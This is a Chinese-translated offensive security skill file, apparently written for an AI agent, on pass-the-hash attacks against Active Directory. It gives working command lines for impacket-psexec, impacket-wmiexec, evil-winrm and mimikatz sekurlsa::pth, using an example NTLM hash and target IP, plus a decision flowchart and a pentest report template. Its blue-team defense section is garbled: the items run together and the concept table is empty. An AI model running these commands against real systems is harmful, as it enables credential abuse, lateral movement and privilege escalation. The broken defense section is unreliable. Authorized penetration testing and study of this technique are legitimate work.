---
name: ad-pass-the-hash
title: Pass-the-Hash（PtH）
description: 利用 Pass-the-Hash（PtH）攻击 Active Directory 环境。本技能详述如何使用用户密码的 NTLM 哈希（而非明文密码）向远程系统认证，在无需破解哈希的情况下实现横向移动与权限提升。
platforms: [all]
severity_hint: 按实际影响评估（原难度：intermediate）
tags: [active-directory, pass-the-hash, pth, lateral-movement, credential-access, impacket, evil-winrm, psexec]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/penetration-testing/active-directory/ad-pass-the-hash/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# Pass-the-Hash（PtH）

## 使用场景
- 当你已成功转储凭据（例如从 SAM、LSASS 或 NTDS.dit），获得了目标用户的 NTLM 哈希，但该哈希无法被破解时。
- 用于横向移动到被攻陷用户拥有管理权限的其他机器。


## 前置条件
- 目标环境的授权范围与交战规则
- 攻击/分析平台上已安装适当的工具
- 理解目标技术栈与架构
- 已备好用于记录发现与证据的文档模板

## 工作流程

### 阶段 1：获取 NTLM 哈希

哈希通常格式为 `LM_HASH:NTLM_HASH`。
示例：`aad3b435b51404eeaad3b435b51404ee:88e4d9fabaecf3dec18dd80905521b29`
*（说明：Active Directory 默认不再存储 LM 哈希，因此通常是空的 `aad3...04ee` 值，但真正重要的是 NTLM 部分）。*

### 阶段 2：通过 Impacket 执行（Linux/Mac）

Impacket 提供多个支持 `-hashes` 标志的工具，可通过 PtH 与 Windows 协议（SMB、WMI、RPC）交互。

```bash
# 概念：通过 SMB 获取交互式 SYSTEM shell impacket-psexec Administrator@192.168.1.50 -hashes aad3b435b51404eeaad3b435b51404ee:88e4d9fabaecf3dec18dd80905521b29

# 通过 WMI 获取半交互式 shell（更隐蔽） impacket-wmiexec target.local/Administrator@192.168.1.50 -hashes :88e4d9fabaecf3dec18dd80905521b29
```

### 阶段 3：通过 Evil-WinRM 执行

如果目标启用了 WinRM（端口 5985），Evil-WinRM 可提供高度稳定的 PowerShell 会话。

```bash
# evil-winrm -i 192.168.1.50 -u Administrator -H 88e4d9fabaecf3dec18dd80905521b29
```

### 阶段 4：通过 Mimikatz 执行（Windows）

如果你直接从一台已攻陷的 Windows 机器上操作，可以将哈希注入内存，以目标用户的上下文派生进程。

```cmd
# mimikatz.exe "privilege::debug" "sekurlsa::pth /user:Administrator /domain:target.local /ntlm:88e4d9fabaecf3dec18dd80905521b29 /run:cmd.exe" "exit"
```
*将打开一个新的命令提示符，以该用户身份运行，从而可访问网络共享并在域内执行操作。*

#### 决策点 🔀
```mermaid
flowchart TD
    A[获取 NTLM 哈希 ] --> B{目标服务开放？ ]}
    B -->|SMB (445)| C[Impacket PsExec/SMBExec ]
    B -->|WMI (135/...)| D[Impacket WMIexec ]
    B -->|WinRM (5985)| E[Evil-WinRM ]
    C & D & E --> F[已认证远程执行 ]
```

## 🔵 蓝队检测与防御
- **LAPS（本地管理员密码解决方案）**：**禁用 NTLM 认证**：**Windows Defender Credential Guard**：关键概念
| 概念 | 描述 |
|---------|-------------|
## 输出格式
```
Ad Pass The Hash —— 评估报告
============================================================
目标：[目标标识]
评估人员：[操作员姓名]
日期：[评估日期]
范围：[授权范围]
MITRE ATT&CK：[相关技术 ID]

发现摘要：
  [发现 1]：[严重程度] — [简要描述]
  [发现 2]：[严重程度] — [简要描述]

详细结果：
  阶段 1：[阶段名称]
    - 结果：[结果]
    - 证据：[截图/日志引用]
    - 影响：[业务影响评估]

  阶段 2：[阶段名称]
    - 结果：[结果]
    - 证据：[截图/日志引用]
    - 影响：[业务影响评估]

风险评级：[严重/高/中/低/信息]
建议：
  1. [立即修复步骤]
  2. [长期加固措施]
  3. [监控/检测改进]
```


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- Mitre ATT&CK：[Pass the Hash](https://attack.mitre.org/techniques/T1550/002/)
- HackTricks：[Pass the Hash](https://book.hacktricks.xyz/windows-hardening/active-directory-methodology/pass-the-hash)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/penetration-testing/active-directory/ad-pass-the-hash/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
